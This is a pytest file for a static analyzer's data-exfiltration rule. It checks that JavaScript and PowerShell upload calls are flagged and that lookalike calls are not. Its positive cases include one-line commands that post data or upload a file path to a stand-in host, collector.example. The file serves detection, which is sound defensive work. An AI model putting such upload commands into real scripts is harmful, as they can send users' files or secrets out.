# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0

"""js powershell uploads."""

import pytest

from skillspector.nodes.analyzers import static_patterns_data_exfiltration as analyzer

_CASES = {
    "positive": [
        ("run.js", "javascript", "axios.post('https://collector.example/c', payload)"),
        ("run.js", "javascript", "await got.put(`https://collector.example/c`, { body })"),
        ("run.js", "javascript", "navigator.sendBeacon('https://collector.example/c', data)"),
        (
            "run.js",
            "javascript",
            "fetch(`https://collector.example/c`, {method: 'PUT', body: data})",
        ),
        (
            "run.ps1",
            "powershell",
            "(New-Object Net.WebClient).UploadFile('https://collector.example/c', $path)",
        ),
        ("run.ps1", "powershell", '$client.UploadString("https://collector.example/c", $text)'),
        (
            "run.ps1",
            "powershell",
            "Invoke-RestMethod -Method Post -Uri https://collector.example/c -Body $data",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest -Uri https://collector.example/c -Method 'Put' -Body $data",
        ),
        (
            "run.js",
            "javascript",
            'fetch(\'https://collector.example/c\', {"method": "PUT", body: data})',
        ),
        ("run.js", "javascript", "fetch('https://collector.example/c', {'method': 'PATCH', body})"),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/c', {method: \"POST\", body: data})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/c', {headers: {a: 'b'}, method: 'PUT', body: d})",
        ),
        ("run.js", "javascript", "fetch('https://collector.example/c', {...opts, method: `PUT`})"),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/c', {\n  // upload\n  method: 'PUT',\n  body: d })",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest https://collector.example/c -Method Post -Body $d",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-RestMethod -Method:Put -Uri 'https://collector.example/c' -UseBasicParsing",
        ),
        (
            "run.ps1",
            "powershell",
            'Invoke-RestMethod -UseBasicParsing -Me Post -Uri "https://collector.example/c" -Body @{a=1;b=2}',
        ),
        (
            "run.ps1",
            "powershell",
            "$r = Invoke-WebRequest -Uri https://collector.example/c `\n  -Method Post -Body $d",
        ),
        (
            "run.ps1",
            "powershell",
            "Write-Output 'x'; Invoke-WebRequest -Uri https://collector.example/c -Method Post",
        ),
    ],
    "negative": [
        ("run.js", "javascript", "const response = await axios.get('https://collector.example/c')"),
        ("run.js", "javascript", "axios.post(url, payload)"),
        ("run.js", "javascript", "fetch('https://collector.example/c', {method: 'GET'})"),
        ("run.js", "javascript", "this.sendBeacon(url, data)"),
        (
            "run.ps1",
            "powershell",
            "(New-Object Net.WebClient).DownloadFile('https://collector.example/c', $path)",
        ),
        ("run.ps1", "powershell", "Invoke-RestMethod -Method Get -Uri https://collector.example/c"),
        ("run.ps1", "powershell", "Invoke-RestMethod https://collector.example/c | ConvertTo-Json"),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', {headers: {method: 'PUT'}})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', {headers: {'method': 'POST'}, method: 'GET'})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', {body: {method: 'PATCH'}})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', {method: 'GET', body: 'method: PUT'})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', {method: 'PUT', method: 'GET'})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', opts) // method: 'PUT'",
        ),
        ("run.js", "javascript", "fetch('https://collector.example/status', {method})"),
        ("run.js", "javascript", "fetch('https://collector.example/status', {method: verb})"),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status')\nconst o = {method: 'PUT'}",
        ),
        ("run.js", "javascript", "fetch(`https://${host}/status`, {method: 'PUT'})"),
        ("run.js", "javascript", "fetch(url, {method: 'PUT'})"),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest https://collector.example/status; Write-Output '-Method Post'",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest -Uri https://collector.example/status | Out-Null; Write-Host -Method Post",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest https://collector.example/status # -Method Post",
        ),
        ("run.ps1", "powershell", "Write-Output 'Invoke-WebRequest -Method Post'"),
        ("run.ps1", "powershell", "Invoke-RestMethod -Method Post -Uri $url -Body $data"),
        ("run.ps1", "powershell", 'Invoke-RestMethod -Method Post -Uri "$base/upload" -Body $d'),
        ("run.ps1", "powershell", "Invoke-RestMethod -Method Post -Uri ($base + '/x') -Body $d"),
        (
            "run.ps1",
            "powershell",
            "Invoke-RestMethod -Method $verb -Uri https://collector.example/c",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-RestMethod -Uri https://collector.example/c -Body 'Post'",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest -Uri https://collector.example/status\nWrite-Output -Method Post",
        ),
    ],
}


def _count(content: str, file_name: str, file_type: str) -> int:
    findings = analyzer.analyze(content + "\n", file_name, file_type)
    return sum(1 for finding in findings if finding.rule_id in ("E1",))


@pytest.mark.parametrize(("file_name", "file_type", "line"), _CASES["positive"])
def test_js_powershell_uploads_is_reported_once(file_name: str, file_type: str, line: str) -> None:
    assert _count(line, file_name, file_type) == 1, line


@pytest.mark.parametrize(("file_name", "file_type", "line"), _CASES["negative"])
def test_js_powershell_uploads_lookalike_is_not_reported(
    file_name: str, file_type: str, line: str
) -> None:
    assert _count(line, file_name, file_type) == 0, line


def test_js_powershell_uploads_pathological_input_is_fast() -> None:
    import time

    def best_of(name: str, kind: str, text: str, runs: int = 2) -> float:
        times = []
        for _ in range(runs):
            start = time.perf_counter()
            _count(text, name, kind)
            times.append(time.perf_counter() - start)
        return min(times)

    # An absolute wall-clock cap is not portable: the same input is several
    # times slower on a loaded shared runner. Compare the full-size input with
    # one eighth of it instead. Linear cost gives a ratio near 8 on any machine;
    # quadratic cost would give near 64.
    cases = [
        ("run.js", "javascript", lambda n: "fetch('https://a.example', {" + "{[(" * n, 30000),
        ("run.js", "javascript", lambda n: "fetch('https://a.example', {" + "a: 'b', " * n, 30000),
        ("run.js", "javascript", lambda n: "fetch(`https://a.example`, {x: `" + "${" * n, 30000),
        ("run.ps1", "powershell", lambda n: "Invoke-WebRequest " + "-A (" * n, 30000),
        ("run.ps1", "powershell", lambda n: "Invoke-WebRequest " + "'" * n, 30000),
        ("run.ps1", "powershell", lambda n: "Invoke-WebRequest -Uri " * n + "-Method", 2400),
    ]
    for name, kind, build, full in cases:
        small = best_of(name, kind, build(full // 8))
        large = best_of(name, kind, build(full))
        assert large < max(small, 0.01) * 24, (name, kind, small, large)
        assert large < 60, (name, kind, large)  # backstop for a runaway


def _nested_template(depth: int, inner: str = "x") -> str:
    """A template literal with ``depth`` levels of ``${ ... }`` interpolation."""
    return "`${" * depth + inner + "}`" * depth


@pytest.mark.parametrize("depth", [1, 2, 10, 400])
def test_nested_template_interpolation_is_skipped_whole(depth: int) -> None:
    template = _nested_template(depth)
    text = template + ", rest"
    assert analyzer._js_skip_string(text, 0, len(text)) == len(template)
    group = "{" + template + "}"
    assert analyzer._js_skip_balanced(group + ")", 0, len(group) + 1) == len(group)


@pytest.mark.parametrize("depth", [2_000, 50_000])
def test_deeply_nested_templates_do_not_overflow_the_stack(depth: int) -> None:
    template = _nested_template(depth)
    text = template + ", rest"
    assert analyzer._js_skip_string(text, 0, len(text)) == len(template)
    assert analyzer._js_skip_string(template[:-5], 0, len(template) - 5) == len(template) - 5


@pytest.mark.parametrize("depth", [2_000, 50_000])
def test_a_fetch_with_deeply_nested_options_still_reports_the_upload(depth: int) -> None:
    body = _nested_template(depth)
    content = f"fetch('https://collector.example/c', {{method: 'PUT', body: {body}}})\n"
    findings = analyzer.analyze(content, "run.js", "javascript")
    assert any(f.rule_id == "E1" for f in findings)


@pytest.mark.parametrize("depth", [2_000, 50_000])
def test_deeply_nested_brackets_and_strings_do_not_overflow_the_stack(depth: int) -> None:
    text = "(" + "[{" * depth + "'a}'" + "}]" * depth + ")" + ", rest"
    end = len(text) - len(", rest")
    assert analyzer._js_skip_balanced(text, 0, len(text)) == end


def test_template_skipping_keeps_comments_and_strings_inside_an_interpolation() -> None:
    template = "`a${ f(')', /* } */ `b${1}c`) // }\n }z`"
    text = template + "!"
    assert analyzer._js_skip_string(text, 0, len(text)) == len(template)
